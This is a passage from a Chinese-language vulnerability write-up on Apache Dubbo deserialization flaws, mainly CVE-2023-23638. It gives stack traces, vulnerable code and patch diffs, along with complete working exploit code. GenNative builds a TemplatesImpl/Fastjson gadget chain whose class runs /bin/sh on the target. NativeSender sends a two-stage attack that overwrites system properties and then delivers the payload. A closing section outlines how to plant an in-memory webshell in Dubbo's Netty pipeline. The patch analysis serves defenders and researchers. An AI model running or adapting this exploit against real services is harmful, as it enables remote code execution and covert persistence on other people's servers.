java.lang.Exception: STACK_PROBE_BCEL
	at $$BCEL$$$l$8b$I$A$A$A$A$A$A$...$L$b7$88$3eM$K$C$A$A.<clinit>(StackProbe.java:3)
	at sun.reflect.NativeConstructorAccessorImpl.newInstance0(Native Method)
	at sun.reflect.NativeConstructorAccessorImpl.newInstance(NativeConstructorAccessorImpl.java:62)
	at sun.reflect.DelegatingConstructorAccessorImpl.newInstance(DelegatingConstructorAccessorImpl.java:45)
	at java.lang.reflect.Constructor.newInstance(Constructor.java:423)
	at java.lang.Class.newInstance(Class.java:442)
	at java.beans.Beans.instantiate(Beans.java:229)
	at java.beans.Beans.instantiate(Beans.java:77)
	at sun.reflect.NativeMethodAccessorImpl.invoke0(Native Method)
	at sun.reflect.NativeMethodAccessorImpl.invoke(NativeMethodAccessorImpl.java:62)
	at sun.reflect.DelegatingMethodAccessorImpl.invoke(DelegatingMethodAccessorImpl.java:43)
	at java.lang.reflect.Method.invoke(Method.java:498)
	at sun.reflect.misc.Trampoline.invoke(MethodUtil.java:71)
	at sun.reflect.NativeMethodAccessorImpl.invoke0(Native Method)
	at sun.reflect.NativeMethodAccessorImpl.invoke(NativeMethodAccessorImpl.java:62)
	at sun.reflect.DelegatingMethodAccessorImpl.invoke(DelegatingMethodAccessorImpl.java:43)
	at java.lang.reflect.Method.invoke(Method.java:498)
	at sun.reflect.misc.MethodUtil.invoke(MethodUtil.java:275)
	at java.beans.Statement.invokeInternal(Statement.java:292)
	at java.beans.Statement.access$000(Statement.java:58)
	at java.beans.Statement$2.run(Statement.java:185)
	at java.security.AccessController.doPrivileged(Native Method)
	at java.beans.Statement.invoke(Statement.java:182)
	at java.beans.Expression.getValue(Expression.java:155)
	at com.alibaba.fastjson.serializer.ASMSerializer_5_Expression.write(Unknown Source)
	at com.alibaba.fastjson.serializer.ListSerializer.write(ListSerializer.java:135)
	at com.alibaba.fastjson.serializer.JSONSerializer.write(JSONSerializer.java:285)
	at com.alibaba.fastjson.JSON.toJSONString(JSON.java:973)
	at com.alibaba.fastjson.JSON.toString(JSON.java:967)
	at java.lang.String.valueOf(String.java:2994)
	at java.lang.StringBuilder.append(StringBuilder.java:131)
	at com.alibaba.com.caucho.hessian.io.Hessian2Input.expect(Hessian2Input.java:3566)
	at com.alibaba.com.caucho.hessian.io.Hessian2Input.readString(Hessian2Input.java:1883)
	at org.apache.dubbo.common.serialize.hessian2.Hessian2ObjectInput.readUTF(Hessian2ObjectInput.java:90)
	at org.apache.dubbo.rpc.protocol.dubbo.DecodeableRpcInvocation.decode(DecodeableRpcInvocation.java:115)
	at org.apache.dubbo.rpc.protocol.dubbo.DecodeableRpcInvocation.decode(DecodeableRpcInvocation.java:83)
	at org.apache.dubbo.remoting.transport.DecodeHandler.decode(DecodeHandler.java:57)
	at org.apache.dubbo.remoting.transport.DecodeHandler.received(DecodeHandler.java:44)
	at org.apache.dubbo.remoting.transport.dispatcher.ChannelEventRunnable.run(ChannelEventRunnable.java:57)
	at java.util.concurrent.ThreadPoolExecutor.runWorker(ThreadPoolExecutor.java:1149)
	at java.util.concurrent.ThreadPoolExecutor$Worker.run(ThreadPoolExecutor.java:624)
	at org.apache.dubbo.common.threadlocal.InternalRunnable.run(InternalRunnable.java:41)
	at java.lang.Thread.run(Thread.java:748)

```

### 3.4 补丁分析

`apache/dubbo-hessian-lite` 的 commit `ca45bf8f8f41` 去掉了 `Hessian2Input.expect()`、`AbstractDeserializer`、`AbstractListDeserializer`、`AbstractMapDeserializer`、`JavaDeserializer` 异常消息里拼接 `obj` / `value` 的逻辑，并在已有的 `DENY_CLASS` 中补充了 `java.awt.` 和 `javax.swing.`。

```diff
--- a/src/main/java/com/alibaba/com/caucho/hessian/io/Hessian2Input.java
+++ b/src/main/java/com/alibaba/com/caucho/hessian/io/Hessian2Input.java
                 if (obj != null) {
                     return error("expected " + expect
                             + " at 0x" + Integer.toHexString(ch & 0xff)
-                            + " " + obj.getClass().getName() + " (" + obj + ")");
+                            + " " + obj.getClass().getName());
                 } else
                     return error("expected " + expect
                             + " at 0x" + Integer.toHexString(ch & 0xff) + " null");
```

同一报文在 hessian-lite 3.2.13 的 3.1.5 上只抛类型错误，不会再触发 `JSONArray.toString()`，`HessianProtocolException` 的信息为 `expected string at 0x71 com.alibaba.fastjson.JSONArray`。

## 0x04 CVE-2023-23638

### 4.1 影响版本

- Dubbo 2.7.0–2.7.21，修复于 2.7.22
- Dubbo 3.0.0–3.0.13，修复于 3.0.14
- Dubbo 3.1.0–3.1.5，修复于 3.1.6

### 4.2 漏洞分析

两条关键分支都在 `GenericFilter.invoke()`，Dubbo 3.1.5 的 104–148 行。

```java
if (StringUtils.isEmpty(generic)
    || ProtocolUtils.isDefaultGenericSerialization(generic)
    || ProtocolUtils.isGenericReturnRawResult(generic)) {
    try {
        args = PojoUtils.realize(args, params, method.getGenericParameterTypes());
    } catch (IllegalArgumentException e) {
        throw new RpcException(e);
    }
} else if (ProtocolUtils.isGsonGenericSerialization(generic)) {
    args = getGsonGenericArgs(args, method.getGenericParameterTypes());
} else if (ProtocolUtils.isJavaGenericSerialization(generic)) {
    Configuration configuration = ApplicationModel.ofNullable(applicationModel).getModelEnvironment().getConfiguration();
    if (!configuration.getBoolean(CommonConstants.ENABLE_NATIVE_JAVA_GENERIC_SERIALIZE, false)) {
        String notice = "Trigger the safety barrier! " +
            "Native Java Serializer is not allowed by default." +
            "This means currently maybe being attacking by others. " +
            "If you are sure this is a mistake, " +
            "please set `" + CommonConstants.ENABLE_NATIVE_JAVA_GENERIC_SERIALIZE + "` enable in configuration! " +
            "Before doing so, please make sure you have configure JEP290 to prevent serialization attack.";
        logger.error(CONFIG_FILTER_VALIDATION_EXCEPTION, "", "", notice);
        throw new RpcException(new IllegalStateException(notice));
    }

    for (int i = 0; i < args.length; i++) {
        if (byte[].class == args[i].getClass()) {
            try (UnsafeByteArrayInputStream is = new UnsafeByteArrayInputStream((byte[]) args[i])) {
                args[i] = applicationModel.getExtensionLoader(Serialization.class)
                    .getExtension(GENERIC_SERIALIZATION_NATIVE_JAVA)
                    .deserialize(null, is).readObject();
            } catch (Exception e) {
                throw new RpcException("Deserialize argument [" + (i + 1) + "] failed.", e);
            }
        } else {
            throw new RpcException(
                "Generic serialization [" +
                    GENERIC_SERIALIZATION_NATIVE_JAVA +
                    "] only support message type " +
                    byte[].class +
                    " and your message type is " +
                    args[i].getClass());
        }
    }
}
```

阶段一走 `generic=raw.return`，传入的 `Map` 指定 `"class": "java.lang.System"` 和 `"properties"`，`PojoUtils.realize0()` 只调用 `SerializeClassChecker.getInstance().validateClass()` 检查黑名单前缀，没有拦截 `java.lang.System`，也没有 `Serializable` 检查。

```java
if (pojo instanceof Map<?, ?> && type != null) {
    Object className = ((Map<Object, Object>) pojo).get("class");
    if (className instanceof String) {
        SerializeClassChecker.getInstance().validateClass((String) className);
        if (!CLASS_NOT_FOUND_CACHE.containsKey(className)) {
            try {
                type = ClassUtils.forName((String) className);
            } catch (ClassNotFoundException e) {
                CLASS_NOT_FOUND_CACHE.put((String) className, NOT_FOUND_VALUE);
            }
        }
    }
    // ...
    dest = newInstance(type);
    history.put(pojo, dest);
    for (Map.Entry<Object, Object> entry : map.entrySet()) {
        Object key = entry.getKey();
        if (key instanceof String) {
            String name = (String) key;
            Object value = entry.getValue();
            if (value != null) {
                Method method = getSetterMethod(dest.getClass(), name, value.getClass());
                if (method != null) {
                    if (!method.isAccessible()) {
                        method.setAccessible(true);
                    }
                    Type ptype = method.getGenericParameterTypes()[0];
                    value = realize0(value, method.getParameterTypes()[0], ptype, history);
                    method.invoke(dest, value); // PojoUtils.java:525
                }
            }
        }
    }
}
```

`java.lang.System` 是 `final` 类且构造器私有，能实例化来自 `PojoUtils.newInstance()` 的失败回退，对应 598–626 行。

```java
private static Object newInstance(Class<?> cls) {
    try {
        return cls.newInstance();
    } catch (Throwable t) {
        Constructor<?>[] constructors = cls.getDeclaredConstructors();
        if (constructors.length == 0) {
            throw new RuntimeException("Illegal constructor: " + cls.getName());
        }
        Throwable lastError = null;
        Arrays.sort(constructors, Comparator.comparingInt(a -> a.getParameterTypes().length));
        for (Constructor<?> constructor : constructors) {
            try {
                constructor.setAccessible(true);
                Object[] parameters = Arrays.stream(constructor.getParameterTypes()).map(PojoUtils::getDefaultValue).toArray();
                return constructor.newInstance(parameters);
            } catch (Throwable e) {
                lastError = e;
            }
        }
        throw new RuntimeException(lastError.getMessage(), lastError);
    }
}
```

阶段二切到 `generic=nativejava`，传入原生序列化的 `HashMap` → `BadAttributeValueExpException` → Fastjson `JSONArray` → `TemplatesImpl` 对象图；JDK 8u201 中 `BadAttributeValueExpException.readObject()` 在无 `SecurityManager` 时调用 `valObj.toString()`，触发 Fastjson 1.2.83 遍历已有对象引用并调用 `TemplatesImpl.getOutputProperties()`，这个过程不经过 `JSON.parseObject()` 与 autoType 检查，`TemplatesImpl` 实例化完成后，Fastjson 继续序列化 `getStylesheetDOM()` 会在 JDK 8u201 抛出 NPE 并被包装成 `Deserialize argument [1] failed`。

### 4.3 利用与 payload

CVE-2023-23638 同样只有两个类，`GenNative` 内嵌 `Translet` 静态类并生成原生序列化数据，`NativeSender` 负责发包。

`getSetterMethod()` 命中静态方法 `System.setProperties(Properties)` 后会整体替换系统属性表，完全盲打时需要注意两个属性缺失后的副作用。

| 除开关外额外传入的属性                            | 阶段 A 响应                                 | 后续执行                       |
| ------------------------------------------------- | ------------------------------------------- | ------------------------------ |
| 无                                                | `SerializerFactory.isJava8()` 抛 NPE        | `os.name` 为空导致进程启动失败 |
| `os.name=Linux`                                   | `isJava8()` 仍抛 NPE                        | 可执行                         |
| `os.name=Linux`、`java.specification.version=1.8` | 预期 `GenericException: ClassCastException` | 可执行                         |

`hessian-lite` 的 `SerializerFactory.isJava8()` 会解析 `System.getProperty("java.specification.version")`，缺了会在响应序列化阶段抛 NPE，JDK 8 的 `UNIXProcess.Platform.get()` 会读取 `os.name`，缺了在调用外部命令时直接抛 NPE，因此最小干净组合需要同时带上这三个键，替换完成后目标 JVM 会丢失其余系统属性。

```java
import com.alibaba.fastjson.JSONArray;
import com.sun.org.apache.xalan.internal.xsltc.DOM;
import com.sun.org.apache.xalan.internal.xsltc.TransletException;
import com.sun.org.apache.xalan.internal.xsltc.runtime.AbstractTranslet;
import com.sun.org.apache.xml.internal.dtm.DTMAxisIterator;
import com.sun.org.apache.xml.internal.serializer.SerializationHandler;
import com.sun.org.apache.xalan.internal.xsltc.trax.TemplatesImpl;

import javax.management.BadAttributeValueExpException;
import java.io.ByteArrayOutputStream;
import java.io.InputStream;
import java.io.ObjectOutputStream;
import java.lang.reflect.Field;
import java.nio.file.Files;
import java.nio.file.Paths;
import java.util.HashMap;

public class GenNative {
    public static void main(String[] args) throws Exception {
        String classFile = args.length > 0 ? args[0] : "CalcTranslet.class";
        String output = args.length > 1 ? args[1] : "native.ser";
        byte[] calcClass = Files.readAllBytes(Paths.get(classFile));

        TemplatesImpl templates = TemplatesImpl.class.newInstance();
        setField(templates, "_bytecodes", new byte[][]{calcClass});
        setField(templates, "_name", "Calc");

        JSONArray array = new JSONArray();
        array.add(templates);

        BadAttributeValueExpException value = new BadAttributeValueExpException(null);
        setField(value, "val", array);

        HashMap<Object, Object> root = new HashMap<>();
        root.put(templates, value);

        ByteArrayOutputStream bos = new ByteArrayOutputStream();
        ObjectOutputStream oos = new ObjectOutputStream(bos);
        oos.writeObject(root);
        oos.flush();
        oos.close();
        Files.write(Paths.get(output), bos.toByteArray());
        System.out.println("wrote " + output + " (" + bos.size() + " bytes)");
    }

    private static byte[] readResource(String name) throws Exception {
        try (InputStream in = GenNative.class.getResourceAsStream(name)) {
            if (in == null) {
                throw new IllegalStateException("resource not found: " + name);
            }
            ByteArrayOutputStream out = new ByteArrayOutputStream();
            byte[] buffer = new byte[8192];
            int n;
            while ((n = in.read(buffer)) != -1) {
                out.write(buffer, 0, n);
            }
            return out.toByteArray();
        }
    }

    private static void setField(Object target, String name, Object value) throws Exception {
        Field field = target.getClass().getDeclaredField(name);
        field.setAccessible(true);
        field.set(target, value);
    }

public static class Translet extends AbstractTranslet {
    public Translet() {
        transletVersion = CURRENT_TRANSLET_VERSION;
        namesArray = new String[0];
        urisArray = new String[0];
        typesArray = new int[0];
        namespaceArray = new String[0];
    }

    static {
        try {
            String marker = System.getenv("PWN_MARKER");
            String nonce = System.getenv("PWN_NONCE");
            if (marker == null || marker.isEmpty() || nonce == null || nonce.isEmpty()) {
                throw new IllegalStateException("PWN_MARKER and PWN_NONCE must be set inside the target container");
            }
            String command = "umask 022; { id; date -u '+%Y-%m-%dT%H:%M:%SZ'; echo pid=$$; } > "
                    + quote(marker + ".id")
                    + "; printf '%s\\n' " + quote(nonce) + " > " + quote(marker);
            Process process = new ProcessBuilder("/bin/sh", "-c", command)
                    .redirectErrorStream(true)
                    .start();
            process.waitFor();
        } catch (Throwable t) {
            t.printStackTrace(System.out);
        }
    }

    private static String quote(String value) {
        return "'" + value.replace("'", "'\\''") + "'";
    }

    public void transform(DOM document, SerializationHandler[] handlers) throws TransletException {
    }

    public void transform(DOM document, DTMAxisIterator iterator, SerializationHandler handler) throws TransletException {
    }
}

}
```

```java
import org.apache.dubbo.config.ApplicationConfig;
import org.apache.dubbo.config.ReferenceConfig;
import org.apache.dubbo.config.RegistryConfig;
import org.apache.dubbo.rpc.service.GenericService;

import java.nio.file.Files;
import java.nio.file.Paths;
import java.util.HashMap;
import java.util.Map;
import java.util.Properties;

public final class NativeSender {
    private static final String REGISTRY = "zookeeper://zk-315:2181";
    private static final String SERVICE = "com.example.micro.ProviderMain$DemoService";
    private static final String METHOD = "hello";
    private static final String PAYLOAD = "native-315.ser";
    private static final String ENABLE = "dubbo.security.serialize.generic.native-java-enable";

    public static void main(String[] args) throws Exception {
        Properties props = new Properties();
        props.setProperty("os.name", "Linux");
        props.setProperty("java.specification.version", "1.8");
        props.setProperty(ENABLE, "true");

        byte[] nativePayload = Files.readAllBytes(Paths.get(PAYLOAD));
        execute(REGISTRY, SERVICE, METHOD, nativePayload, props);
    }

    public static void execute(String registryAddress, String serviceName,
                               String method, byte[] nativePayload, Properties props) throws Exception {
        GenericService rawService = service(registryAddress, serviceName, "raw.return");
        GenericService nativeService = service(registryAddress, serviceName, "nativejava");

        Map<String, Object> map = new HashMap<>();
        map.put("class", "java.lang.System");
        map.put("properties", props);

        try {
            rawService.$invoke(method, new String[]{"java.lang.String"}, new Object[]{map});
            System.out.println("STAGE_A_SENT");
        } catch (Throwable t) {
            System.out.println("[*] stage A exception: " + t);
        }

        try {
            nativeService.$invoke(method, new String[]{"java.lang.String"}, new Object[]{nativePayload});
            System.out.println("STAGE_B_SENT");
        } catch (Throwable t) {
            System.out.println("[*] stage B exception: " + t);
        }
    }

    private static GenericService service(String registryAddress, String serviceName, String generic) {
        ReferenceConfig<GenericService> ref = new ReferenceConfig<>();
        ref.setApplication(new ApplicationConfig("dubbo-blackbox"));
        ref.setRegistry(new RegistryConfig(registryAddress));
        ref.setInterface(serviceName);
        ref.setGeneric(generic);
        ref.setCheck(false);
        ref.setRetries(0);
        ref.setTimeout(15000);
        return ref.get();
    }
}
```

阶段一和阶段二的完整 Java 调用栈如下

```text
  [1] java.lang.System.setProperties (System.java:676)
  [2] sun.reflect.NativeMethodAccessorImpl.invoke0 (本机方法)
  [3] sun.reflect.NativeMethodAccessorImpl.invoke (NativeMethodAccessorImpl.java:62)
  [4] sun.reflect.DelegatingMethodAccessorImpl.invoke (DelegatingMethodAccessorImpl.java:43)
  [5] java.lang.reflect.Method.invoke (Method.java:498)
  [6] org.apache.dubbo.common.utils.PojoUtils.realize0 (PojoUtils.java:525)
  [7] org.apache.dubbo.common.utils.PojoUtils.realize (PojoUtils.java:235)
  [8] org.apache.dubbo.common.utils.PojoUtils.realize (PojoUtils.java:118)
  [9] org.apache.dubbo.rpc.filter.GenericFilter.invoke (GenericFilter.java:108)
  [10] org.apache.dubbo.rpc.cluster.filter.FilterChainBuilder$CopyOfFilterChainNode.invoke (FilterChainBuilder.java:327)
  [11] org.apache.dubbo.rpc.filter.ClassLoaderFilter.invoke (ClassLoaderFilter.java:54)
  [12] org.apache.dubbo.rpc.cluster.filter.FilterChainBuilder$CopyOfFilterChainNode.invoke (FilterChainBuilder.java:327)
  [13] org.apache.dubbo.rpc.filter.EchoFilter.invoke (EchoFilter.java:41)
  [14] org.apache.dubbo.rpc.cluster.filter.FilterChainBuilder$CopyOfFilterChainNode.invoke (FilterChainBuilder.java:327)
  [15] org.apache.dubbo.rpc.filter.ProfilerServerFilter.invoke (ProfilerServerFilter.java:57)
  [16] org.apache.dubbo.rpc.cluster.filter.FilterChainBuilder$CopyOfFilterChainNode.invoke (FilterChainBuilder.java:327)
  [17] org.apache.dubbo.rpc.filter.ContextFilter.invoke (ContextFilter.java:133)
  [18] org.apache.dubbo.rpc.cluster.filter.FilterChainBuilder$CopyOfFilterChainNode.invoke (FilterChainBuilder.java:327)
  [19] org.apache.dubbo.rpc.cluster.filter.FilterChainBuilder$CallbackRegistrationInvoker.invoke (FilterChainBuilder.java:194)
  [20] org.apache.dubbo.rpc.protocol.dubbo.DubboProtocol$1.reply (DubboProtocol.java:156)
  [21] org.apache.dubbo.remoting.exchange.support.header.HeaderExchangeHandler.handleRequest (HeaderExchangeHandler.java:102)
  [22] org.apache.dubbo.remoting.exchange.support.header.HeaderExchangeHandler.received (HeaderExchangeHandler.java:177)
  [23] org.apache.dubbo.remoting.transport.DecodeHandler.received (DecodeHandler.java:53)
  [24] org.apache.dubbo.remoting.transport.dispatcher.ChannelEventRunnable.run (ChannelEventRunnable.java:61)
  [25] java.util.concurrent.ThreadPoolExecutor.runWorker (ThreadPoolExecutor.java:1,149)
  [26] java.util.concurrent.ThreadPoolExecutor$Worker.run (ThreadPoolExecutor.java:624)
  [27] org.apache.dubbo.common.threadlocal.InternalRunnable.run (InternalRunnable.java:41)
  [28] java.lang.Thread.run (Thread.java:748)

```

```text
java.lang.Exception: STACK_PROBE_STAGE2
	at StackTranslet.<clinit>(StackTranslet.java:17)
	at sun.reflect.NativeConstructorAccessorImpl.newInstance0(Native Method)
	at sun.reflect.NativeConstructorAccessorImpl.newInstance(NativeConstructorAccessorImpl.java:62)
	at sun.reflect.DelegatingConstructorAccessorImpl.newInstance(DelegatingConstructorAccessorImpl.java:45)
	at java.lang.reflect.Constructor.newInstance(Constructor.java:423)
	at java.lang.Class.newInstance(Class.java:442)
	at com.sun.org.apache.xalan.internal.xsltc.trax.TemplatesImpl.getTransletInstance(TemplatesImpl.java:455)
	at com.sun.org.apache.xalan.internal.xsltc.trax.TemplatesImpl.newTransformer(TemplatesImpl.java:486)
	at com.sun.org.apache.xalan.internal.xsltc.trax.TemplatesImpl.getOutputProperties(TemplatesImpl.java:507)
	at com.alibaba.fastjson.serializer.ASMSerializer_4_TemplatesImpl.write(Unknown Source)
	at com.alibaba.fastjson.serializer.ListSerializer.write(ListSerializer.java:135)
	at com.alibaba.fastjson.serializer.JSONSerializer.write(JSONSerializer.java:312)
	at com.alibaba.fastjson.JSON.toJSONString(JSON.java:1077)
	at com.alibaba.fastjson.JSON.toString(JSON.java:1071)
	at javax.management.BadAttributeValueExpException.readObject(BadAttributeValueExpException.java:86)
	at sun.reflect.NativeMethodAccessorImpl.invoke0(Native Method)
	at sun.reflect.NativeMethodAccessorImpl.invoke(NativeMethodAccessorImpl.java:62)
	at sun.reflect.DelegatingMethodAccessorImpl.invoke(DelegatingMethodAccessorImpl.java:43)
	at java.lang.reflect.Method.invoke(Method.java:498)
	at java.io.ObjectStreamClass.invokeReadObject(ObjectStreamClass.java:1170)
	at java.io.ObjectInputStream.readSerialData(ObjectInputStream.java:2178)
	at java.io.ObjectInputStream.readOrdinaryObject(ObjectInputStream.java:2069)
	at java.io.ObjectInputStream.readObject0(ObjectInputStream.java:1573)
	at java.io.ObjectInputStream.readObject(ObjectInputStream.java:431)
	at java.util.HashMap.readObject(HashMap.java:1412)
	at sun.reflect.NativeMethodAccessorImpl.invoke0(Native Method)
	at sun.reflect.NativeMethodAccessorImpl.invoke(NativeMethodAccessorImpl.java:62)
	at sun.reflect.DelegatingMethodAccessorImpl.invoke(DelegatingMethodAccessorImpl.java:43)
	at java.lang.reflect.Method.invoke(Method.java:498)
	at java.io.ObjectStreamClass.invokeReadObject(ObjectStreamClass.java:1170)
	at java.io.ObjectInputStream.readSerialData(ObjectInputStream.java:2178)
	at java.io.ObjectInputStream.readOrdinaryObject(ObjectInputStream.java:2069)
	at java.io.ObjectInputStream.readObject0(ObjectInputStream.java:1573)
	at java.io.ObjectInputStream.readObject(ObjectInputStream.java:431)
	at org.apache.dubbo.common.serialize.nativejava.NativeJavaObjectInput.readObject(NativeJavaObjectInput.java:50)
	at org.apache.dubbo.rpc.filter.GenericFilter.invoke(GenericFilter.java:132)
	at org.apache.dubbo.rpc.cluster.filter.FilterChainBuilder$CopyOfFilterChainNode.invoke(FilterChainBuilder.java:327)
	at org.apache.dubbo.rpc.filter.ClassLoaderFilter.invoke(ClassLoaderFilter.java:54)
	at org.apache.dubbo.rpc.cluster.filter.FilterChainBuilder$CopyOfFilterChainNode.invoke(FilterChainBuilder.java:327)
	at org.apache.dubbo.rpc.filter.EchoFilter.invoke(EchoFilter.java:41)
	at org.apache.dubbo.rpc.cluster.filter.FilterChainBuilder$CopyOfFilterChainNode.invoke(FilterChainBuilder.java:327)
	at org.apache.dubbo.rpc.filter.ProfilerServerFilter.invoke(ProfilerServerFilter.java:57)
	at org.apache.dubbo.rpc.cluster.filter.FilterChainBuilder$CopyOfFilterChainNode.invoke(FilterChainBuilder.java:327)
	at org.apache.dubbo.rpc.filter.ContextFilter.invoke(ContextFilter.java:133)
	at org.apache.dubbo.rpc.cluster.filter.FilterChainBuilder$CopyOfFilterChainNode.invoke(FilterChainBuilder.java:327)
	at org.apache.dubbo.rpc.cluster.filter.FilterChainBuilder$CallbackRegistrationInvoker.invoke(FilterChainBuilder.java:194)
	at org.apache.dubbo.rpc.protocol.dubbo.DubboProtocol$1.reply(DubboProtocol.java:156)
	at org.apache.dubbo.remoting.exchange.support.header.HeaderExchangeHandler.handleRequest(HeaderExchangeHandler.java:102)
	at org.apache.dubbo.remoting.exchange.support.header.HeaderExchangeHandler.received(HeaderExchangeHandler.java:177)
	at org.apache.dubbo.remoting.transport.DecodeHandler.received(DecodeHandler.java:53)
	at org.apache.dubbo.remoting.transport.dispatcher.ChannelEventRunnable.run(ChannelEventRunnable.java:61)
	at java.util.concurrent.ThreadPoolExecutor.runWorker(ThreadPoolExecutor.java:1149)
	at java.util.concurrent.ThreadPoolExecutor$Worker.run(ThreadPoolExecutor.java:624)
	at org.apache.dubbo.common.threadlocal.InternalRunnable.run(InternalRunnable.java:41)
	at java.lang.Thread.run(Thread.java:748)

```

### 4.4 补丁分析

3.1.6 的 commit `c71a05a58c9d`（`Enhance Check (#11419)`）移除了旧的 `SerializeClassChecker.java`，将 `Hessian2AllowClassManager` 重命名为 `DefaultSerializeClassChecker`，把 `PojoUtils.realize0()` 接入新检查器并默认开启 `checkSerializable=true`。

```diff
--- a/dubbo-common/src/main/java/org/apache/dubbo/common/utils/PojoUtils.java
+++ b/dubbo-common/src/main/java/org/apache/dubbo/common/utils/PojoUtils.java
         if (pojo instanceof Map<?, ?> && type != null) {
             Object className = ((Map<Object, Object>) pojo).get("class");
             if (className instanceof String) {
-                SerializeClassChecker.getInstance().validateClass((String) className);
                 if (!CLASS_NOT_FOUND_CACHE.containsKey(className)) {
                     try {
-                        type = ClassUtils.forName((String) className);
+                        type = DefaultSerializeClassChecker.getInstance().loadClass(ClassUtils.getClassLoader(), (String) className);
                     } catch (ClassNotFoundException e) {
                         CLASS_NOT_FOUND_CACHE.put((String) className, NOT_FOUND_VALUE);
                     }
                 }
             }
```

```diff
--- a/dubbo-serialization/dubbo-serialization-hessian2/src/main/java/org/apache/dubbo/common/serialize/hessian2/Hessian2AllowClassManager.java
+++ b/dubbo-common/src/main/java/org/apache/dubbo/common/utils/DefaultSerializeClassChecker.java
+    private volatile boolean checkSerializable = true;
...
     public Class<?> loadClass(ClassLoader classLoader, String className) throws ClassNotFoundException {
-        if (checkStatus == SerializeCheckStatus.DISABLED) {
+        Class<?> aClass = loadClass0(classLoader, className);
+        if (checkSerializable && !aClass.isPrimitive() && !Serializable.class.isAssignableFrom(aClass)) {
+            String msg = "[Serialization Security] Serialized class " + className + " has not implement Serializable interface. " +
+                "Current mode is strict check, will disallow to deserialize it by default. ";
+            if (warnedClasses.add(className)) {
+                logger.error(PROTOCOL_UNTRUSTED_SERIALIZE_CLASS, "", "", msg);
+            }
+
+            throw new IllegalArgumentException(msg);
+        }
+
+        return aClass;
+    }
```

`java.lang.System` 未实现 `Serializable`，因此在阶段一即被拦下，阶段二的 `TemplatesImpl` 本身实现了 `Serializable`，补丁阻断的是第一阶段打开 `nativejava` 开关这一步。

## 0x05 Netty 层的扩展思路

纯 Dubbo 服务通常没有 Tomcat/Servlet 容器，看前人是选择在 Dubbo 自带的 Netty 监听链路上落点，适合纯 RPC 服务。

`TemplatesImpl` 触发后，核心逻辑集中在注入服务端 Pipeline 与单端口协议分流两步，先通过 `DubboProtocol.getDubboProtocol().getServers()` 逐层反射拿到 Netty 底层 `ServerChannel` 的 `pipeline()`，在 `ServerBootstrapAcceptor` 前插入代理 `ChannelInboundHandler`；新连接接入时，代理会给子 `Channel` 挂上分流 Handler，预读 `ByteBuf` 头部字节，命中 HTTP 前缀且通过内置请求头校验后，动态添加 `HttpServerCodec` 和内存马 Handler，否则将原始字节还原放行，在不影响原有 Dubbo RPC 流量的前提下复用 20880 端口；排查时重点看服务端与子 `Channel` 的 `pipeline().names()`，`ServerBootstrapAcceptor` 附近是否出现非预期的动态代理或 `HttpServerCodec`。

> https://m0d9.me/2023/03/20/Dubbo-%E5%8E%86%E5%8F%B2%E6%BC%8F%E6%B4%9E%E5%88%86%E6%9E%90/  
> https://github.com/threedr3am/dubbo-exp  
> https://github.com/apache/dubbo/commit/04fc3ce4cc87b9bd09546c12df3f8762b9525da9  
> https://github.com/apache/dubbo/commit/5ad186fa874d9f0dfb87b989e54c1325d39abd40  
> https://github.com/apache/dubbo-hessian-lite/commit/ca45bf8f8f41c6e5f7fb96c8cc6b409384de9a18  
> https://github.com/apache/dubbo/commit/c71a05a58c9db46638417cc6ecee32be5508d92c  
> https://nvd.nist.gov/vuln/detail/CVE-2020-1948  
> https://nvd.nist.gov/vuln/detail/CVE-2020-11995  
> https://nvd.nist.gov/vuln/detail/CVE-2021-43297  
> https://nvd.nist.gov/vuln/detail/CVE-2023-23638